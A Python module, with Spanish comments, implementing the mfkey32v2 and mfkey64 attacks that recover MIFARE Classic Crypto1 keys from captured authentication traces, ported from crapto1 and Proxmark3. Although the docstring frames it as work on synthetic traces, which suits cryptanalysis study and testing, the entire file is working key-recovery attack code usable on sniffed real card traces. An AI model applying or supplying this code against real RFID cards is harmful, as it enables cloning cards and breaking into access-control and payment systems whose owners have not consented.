"""Ataques offline mfkey32v2 y mfkey64 sobre trazas sintéticas.

- mfkey32v2: dos respuestas del lector ({Nr},{Ar}) a (posiblemente) dos Nt.
  Con Ar = suc^64(Nt) se derivan 32 bits de keystream; lfsr_recovery32 da ~2^16
  estados candidatos, se hace rollback para obtener claves candidatas y se
  valida con la segunda traza.
- mfkey64: una traza completa (Nt, {Nr}, {Ar}, {At}). Con {Ar} y {At} se tienen
  64 bits de keystream (Ar=suc^64(Nt), At=suc^96(Nt)); lfsr_recovery64 deja
  normalmente un único estado.

Referencias: mfkey32v2.c de equipter/mfkey32v2 y crypto01.c de crapto1
(Proxmark3, GPL-3.0).
"""

from crypto1 import (
    Crypto1,
    FILTER,
    LF_POLY_EVEN,
    LF_POLY_ODD,
    MASK24,
    MASK32,
    bebit,
    parity32,
    prng_successor,
)
from recovery32 import _extend_simple, lfsr_recovery32


def candidate_states_from_ar(ar_enc: int, nt: int) -> list[tuple[int, int]]:
    return lfsr_recovery32(ar_enc ^ prng_successor(nt, 64), 0)


def keys_from_trace(uid: int, nt: int, nr_enc: int, ar_enc: int) -> list[int]:
    keys = []
    for odd, even in candidate_states_from_ar(ar_enc, nt):
        s = Crypto1(odd=odd, even=even, from_regs=True)
        s.rollback_word(0, 0)
        s.rollback_word(nr_enc, 1)
        s.rollback_word(uid ^ nt, 0)
        keys.append(s.get_lfsr())
    return keys


def mfkey32v2(uid: int, nt0: int, nr0_enc: int, ar0_enc: int,
              nt1: int, nr1_enc: int, ar1_enc: int) -> int | None:
    p64b = prng_successor(nt1, 64)
    for key in keys_from_trace(uid, nt0, nr0_enc, ar0_enc):
        s = Crypto1(key)
        s.word(uid ^ nt1, 0)
        s.word(nr1_enc, 1)
        if ar1_enc == (s.word(0, 0) ^ p64b):
            return key
    return None


# --- lfsr_recovery64 (crapto1) -------------------------------------------

_S1 = [0x62141, 0x310A0, 0x18850, 0x0C428, 0x06214, 0x0310A, 0x85E30, 0xC69AD,
       0x634D6, 0xB5CDE, 0xDE8DA, 0x6F46D, 0xB3C83, 0x59E41, 0xA8995, 0xD027F,
       0x6813F, 0x3409F, 0x9E6FA]
_S2 = [0x3A557B00, 0x5D2ABD80, 0x2E955EC0, 0x174AAF60, 0x0BA557B0, 0x05D2ABD8,
       0x0449DE68, 0x048464B0, 0x42423258, 0x278192A8, 0x156042D0, 0x0AB02168,
       0x43F89B30, 0x61FC4D98, 0x765EAD48, 0x7D8FDD20, 0x7EC7EE90, 0x7F63F748,
       0x79117020]
_T1 = [0x4F37D, 0x279BE, 0x97A6A, 0x4BD35, 0x25E9A, 0x12F4D, 0x097A6, 0x80D66,
       0xC4006, 0x62003, 0xB56B4, 0x5AB5A, 0xA9318, 0xD0F39, 0x6879C, 0xB057B,
       0x582BD, 0x2C15E, 0x160AF, 0x8F6E2, 0xC3DC4, 0xE5857, 0x72C2B, 0x39615,
       0x98DBF, 0xC806A, 0xE0680, 0x70340, 0x381A0, 0x98665, 0x4C332, 0xA272C]
_T2 = [0x3C88B810, 0x5E445C08, 0x2982A580, 0x14C152C0, 0x4A60A960, 0x253054B0,
       0x52982A58, 0x2FEC9EA8, 0x1156C4D0, 0x08AB6268, 0x42F53AB0, 0x217A9D58,
       0x161DC528, 0x0DAE6910, 0x46D73488, 0x25CB11C0, 0x52E588E0, 0x6972C470,
       0x34B96238, 0x5CFC3A98, 0x28DE96C8, 0x12CFC0E0, 0x4967E070, 0x64B3F038,
       0x74F97398, 0x7CDC3248, 0x38CE92A0, 0x1C674950, 0x0E33A4A8, 0x01B959D0,
       0x40DCACE8, 0x26CEDDF0]
_C1 = [0x846B5, 0x4235A, 0x211AD]
_C2 = [0x1A822E0, 0x21A822E0, 0x21A822E0]


def lfsr_recovery64(ks2: int, ks3: int) -> list[tuple[int, int]]:
    oks = [0] * 32
    eks = [0] * 32
    for i in range(30, -1, -2):
        oks[i >> 1] = bebit(ks2, i)
        oks[16 + (i >> 1)] = bebit(ks3, i)
    for i in range(31, -1, -2):
        eks[i >> 1] = bebit(ks2, i)
        eks[16 + (i >> 1)] = bebit(ks3, i)

    states = []
    for i in range(0xFFFFF, -1, -1):
        if FILTER[i] != oks[0]:
            continue
        tbl = [i]
        j = 1
        while tbl and j < 29:
            tbl = _extend_simple(tbl, oks[j])
            j += 1
        if not tbl:
            continue

        low = 0
        for j in range(19):
            low = (low << 1) | parity32(i & _S1[j])
        hi = [parity32(i & _T1[j]) for j in range(32)]

        for tail in tbl:
            s = tail
            ok = True
            for j in range(3):
                s = (s << 1) & MASK32
                s |= parity32((i & _C1[j]) ^ (s & _C2[j]))
                if FILTER[s & 0xFFFFF] != oks[29 + j]:
                    ok = False
                    break
            if not ok:
                continue

            win = 0
            for j in range(19):
                win = ((win << 1) | parity32(s & _S2[j])) & MASK32
            win ^= low
            for j in range(32):
                win = (((win << 1) & MASK32) ^ hi[j] ^ parity32(s & _T2[j])) & MASK32
                if FILTER[win & 0xFFFFF] != eks[j]:
                    ok = False
                    break
            if not ok:
                continue

            s = ((s << 1) | parity32(LF_POLY_EVEN & s)) & MASK32
            odd = (s ^ parity32(LF_POLY_ODD & win)) & MASK24
            states.append((odd, win & MASK24))
    return states


def mfkey64(uid: int, nt: int, nr_enc: int, ar_enc: int, at_enc: int) -> int | None:
    ks2 = ar_enc ^ prng_successor(nt, 64)
    ks3 = at_enc ^ prng_successor(nt, 96)
    for odd, even in lfsr_recovery64(ks2, ks3):
        s = Crypto1(odd=odd, even=even, from_regs=True)
        s.rollback_word(0, 0)
        s.rollback_word(0, 0)
        s.rollback_word(nr_enc, 1)
        s.rollback_word(uid ^ nt, 0)
        key = s.get_lfsr()
        if verify_trace(key, uid, nt, nr_enc, ar_enc, at_enc):
            return key
    return None


def verify_trace(key: int, uid: int, nt: int, nr_enc: int, ar_enc: int, at_enc: int | None = None) -> bool:
    s = Crypto1(key)
    s.word(uid ^ nt, 0)
    s.word(nr_enc, 1)
    if (ar_enc ^ s.word(0, 0)) != prng_successor(nt, 64):
        return False
    if at_enc is not None:
        if (at_enc ^ s.word(0, 0)) != prng_successor(nt, 96):
            return False
    return True
